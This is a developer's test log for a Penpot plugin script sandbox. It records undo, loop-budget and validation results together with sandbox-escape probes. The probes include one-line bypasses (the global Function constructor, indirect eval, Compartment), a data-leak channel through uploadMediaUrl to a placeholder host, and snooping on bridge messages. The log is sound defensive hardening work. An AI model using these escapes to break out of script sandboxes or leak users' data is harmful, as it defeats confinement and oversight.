# Option B verification log (SRS-3) — 2026-12-18, Penpot 2.20.1(-RC1) design.penpot.app, file "New File 2"

Harness: SPIKE_EXEC / SPIKE_HARDEN handlers (src/plugin/spikeHandlers.js), instrumenter src/spike/instrument.js
(copy of scratchpad instrument.mjs), suite runner in SpikePanel (fetches suites from scratch server :5175, posts
results to scratchpad/results/). Build: scratchpad/build-plugin.sh.

## Build findings
- Bundling acorn 8.19.2 into plugin.js -> plugin rejected: `SES_HTML_COMMENT_REJECTED` (acorn regex contains `<!--`/`-->`).
- After escaping those, rejected again: `SES_IMPORT_REJECTED` (acorn error string "Trailing comma is not allowed in import()",
  and my own message "dynamic import() ..."). Post-processing `import()` -> `import\x28)` in strings fixed it.
- => SES source scan rejects 3 token classes: direct `eval(`, HTML comments `<!--`/`-->`, `import(` (also inside strings).

## 1. Undo
- undoBlock10: 10 rects in one block -> 1 Cmd+Z -> count {} (all 10 gone; earlier cleanup not undone).
- undoThrow: 5 rects then throw, block closed in finally -> count 5 -> 1 Cmd+Z -> {} .
- undoNoBlock5: 5 rects (create,name,resize,x,y each) no block -> 1 Cmd+Z only reverted last `y`; 6 Cmd+Z removed
  exactly one shape (y, x, resize(2 steps?), name, create) => ~6 undo steps per shape, ~30 for the script.
- undoAwait: 3 shapes / await sleep(300) / 3 shapes / await waitForLayoutUpdate / 3 shapes (379 ms) -> 1 Cmd+Z -> {}.
- undoBoard: board + 6 appended children + fills -> 1 Cmd+Z, rerun shows 7 (not 14) => whole board undone in 1 step.

## 2. Loop budget (instrumented in the plugin realm, acorn bundled in plugin.js; maxIter 1e6, deadline 10 s)
whileTrue/forEver/forEverNoBlock/doWhile/hugeFor/forOfGen/catchAndContinue/catchInFinally/arrayCallbacks:
 all PW_BUDGET_EXCEEDED in 3-25 ms (count 1000001). recursion/arrowRecursion: RangeError stack overflow in 1 ms (~14k frames).
penpotLoop (`while(true){ penpot.root.children.length }`, maxIter 2e5): PW_TIMEOUT after 10,269 ms, only 21,504 iterations
 (~0.47 ms per penpot.root.children read) -- the Penpot page interval timer showed a 10,322 ms gap: page frozen 10 s.
deadline2s (maxIter 1e12, deadline 2 s): PW_TIMEOUT at 2001 ms (1.33e9 iterations). page gap 2005 ms.
awaitForever: PW_TIMEOUT via Promise.race at 2001 ms. stillResponsive afterwards: OK.
nativeGap: "x".repeat(2**26) runs uninstrumented (native code is not interruptible) -- bounded here.
blockProof (uninstrumented busy loop 1.5 s): plugin-realm timer scheduled at 50 ms fired at 1500 ms; Penpot page
 setInterval gap 1509 ms => plugin realm shares the Penpot page main thread. Unbounded uninstrumented loop NOT run (would freeze user tab).

## Bypass attempts (deny-scan OFF, instrumentation ON)
fnCtorViaProto / fnCtorComputed (k='constr'+'uctor') / genCtor: THROW "Function.prototype.constructor is not a valid constructor." (SES taming)
globalFunction: Function('return 7')() = 7 -> works. globalFunctionUninstrumentedLoop: 5e6 iterations ran with maxIter 1000 => BYPASS
indirectEvalGlobal: globalThis['ev'+'al']('1+1') = 2 -> works (bypass). compartmentEval: new Compartment().evaluate -> works (fresh compartment: no fetch, has Function).
setTimeoutLateShape (instrumented arrow fires after run end): no shape created (sticky PW_RUN_ENDED). 
setTimeoutBoundNative (setTimeout(penpot.createRectangle.bind(penpot),300)): a "Rectangle" WAS created after the run ended (outside undo block) => gap.
setTimeoutString: accepted (see bypass2).
bypass2: setTimeout('globalThis.zzS = 42', 10) -> zzS stays 0: string callbacks are not evaluated.

## 5. Errors / async / flags
flags default (manifest has no "version"): throwValidationErrors=false, naturalChildOrdering=false; waitForLayoutUpdate/waitForSave exist.
errAfterAwait: "TypeError: Cannot read properties of null (reading 'x')", stack `<anonymous>:5:10` for model line 3 col 10 (offset +2 lines).
lineMap (oneLine wrapper `"use strict"; return (async () => { ${code}\n})()`): model 3:5 -> stack 5:5 (+2 lines, col unchanged), same without instrumentation.
lineMap multiLine wrapper: +4 lines. lineMapInLoop: model 2:24 -> 4:24 (insertion `__pwChk();` on line 1 does not shift line 2).
syntax error: acorn gives "Unexpected token (1:10)"; raw new Function gives "Unexpected token ';'" with no position.
waitLayout+waitSave around a tiny script: 89 ms total.
validationOff: resize(-10), fills bad color, x='abc', opacity=5, appendChild('x'), blendMode='banana' => NO throw, silently ignored (values unchanged).
validationOn: each throws "[PENPOT PLUGIN] Value not valid: -10. Code: :resize" / ": [{:fill-color \"notacolor\"}]. Code: :fills" / "abc. Code: :x" / "5. Code: :opacity" / "x. Code: :appendChild-child" / ":banana. Code: :blendMode".
unknown prop r.foo=1: "Cannot add property foo, object is not extensible" in both modes.

## 4. Proxy over penpot
direct (Proxy target = real penpot, methods NOT bound) and shadow (target = {}, methods bound to real penpot): identical results:
 create board+rect+text+ellipse, fills, resize, appendChild, utils.types.isBoard, selection, currentPage.findShapes/getShapeById,
 alignVertical, group: all OK. Denied closePlugin/ui/currentFile.export/uploadMediaUrl throw "penpot.X is not available in scripts".
 Object.keys(proxy) hides 'ui', 'ui' in proxy false. Destructured `const {createRectangle} = penpot; createRectangle()` works (no `this` dependence).
 No SES/frozen-invariant TypeError in direct mode (penpot's props are configurable accessors).
proxiedShape into appendChild (validation on): works, r.parent.id === b.id; BUT b.children[0] === r is false
 (penpot returns fresh wrapper objects -> compare by .id). Fake {id,type} object rejected: "Value not valid: [object Object]. Code: :appendChild-child".

## 3. Network / escape (after `delete globalThis.fetch`)
globals: fetch/XMLHttpRequest/WebSocket/Worker/importScripts/navigator/Image/WebAssembly/EventSource/URL/Blob/window/document/
 self/top/parent/location/localStorage/indexedDB/crypto/MessageChannel/postMessage/performance/queueMicrotask: undefined.
 Present: setTimeout/clearTimeout/setInterval/clearInterval, Compartment, lockdown, harden, eval, Function, structuredClone
 (throws "Illegal invocation"), atob/btoa, TextEncoder/Decoder, console, devicePixelRatio, Temporal, __zod_globalConfig/__zod_globalRegistry (plugin's zod, NOT frozen).
penpotWalk (357 objects reachable from penpot): only hits penpot.location ({baseUrl,href,params}) and root.parent; no window/document/fetch.
ctor chains on penpot / shapes / ui.sendMessage / async fn: all "Function.prototype.constructor is not a valid constructor."
Error/Error.prototype frozen; Object.prototype / Array.prototype pollution: throws (frozen).
dynamic import: SES_IMPORT_REJECTED at new Function time.
EGRESS FOUND: penpot.uploadMediaUrl('x','https://pw-spike-egress-test.invalid/media.png?d=leak2') -> browser POST
 https://design.penpot.app/api/main/methods/create-file-media-object-from-url (400: unresolvable host) => Penpot BACKEND fetches arbitrary URL (server-side egress channel).
 createShapeFromSvgWithImages with <image href="https://...invalid/..."> -> same RPC POST. createShapeFromSvg (plain) -> no request observed.
 invalid fontFamily/fontId -> rejected by validation, no font request observed.
penpot.localStorage.getKeys() -> [] (plugin-scoped). penpot.currentUser -> id,name,avatarUrl,color,sessionId readable. penpot.management -> undefined (scope not global).
hardenDyn: delete Function/eval/Compartment/lockdown/harden/setTimeout/setInterval: all delete=true -> undefined;
 penpot API still works; captured RealFunction still works; app's DRAW_SHAPE baseline 50 calls 1238 ms 0 failures afterwards.

## 7. ui side channel
penpot.ui.sendMessage({fromScript}) arrives in the UI iframe (origin http://localhost:5174) as a stray message.
penpot.ui.onMessage(cb) from a script (uninstrumented) persists after the run and snooped later bridge messages (["SPIKE_EXEC","SPIKE_EXEC"]); bridge kept working.

## 6. Penpot source
penpot/penpot plugins/libs/plugins-runtime/src/lib/bootstrap.ts: repairIntrinsics({evalTaming:'unsafeEval', stackFiltering:'verbose',
 errorTaming:'unsafe', consoleTaming:'unsafe', errorTrapping:'none', unhandledRejectionTrapping:'none'}).
create-sandbox.ts endowments: penpot (Proxy + harden on every return), fetch = safeFetch (credentials 'omit', Authorization '' , any URL),
 setTimeout/setInterval (non-function handler -> noop; ids tracked and cleared on unload), clear*, standard intrinsics, console,
 devicePixelRatio, atob, btoa, structuredClone; penpotMgmt only for manifest scope 'global'.
penpot-plugins (archived) history: evalTaming 'unsafeEval' since first runtime commit ee96862ed5 (2024-02-06); fetch exposed since e3252387bd (2024-05-09).

Cleanup: removed 32 test shapes at the end; page interval monitor cleared; servers stopped.
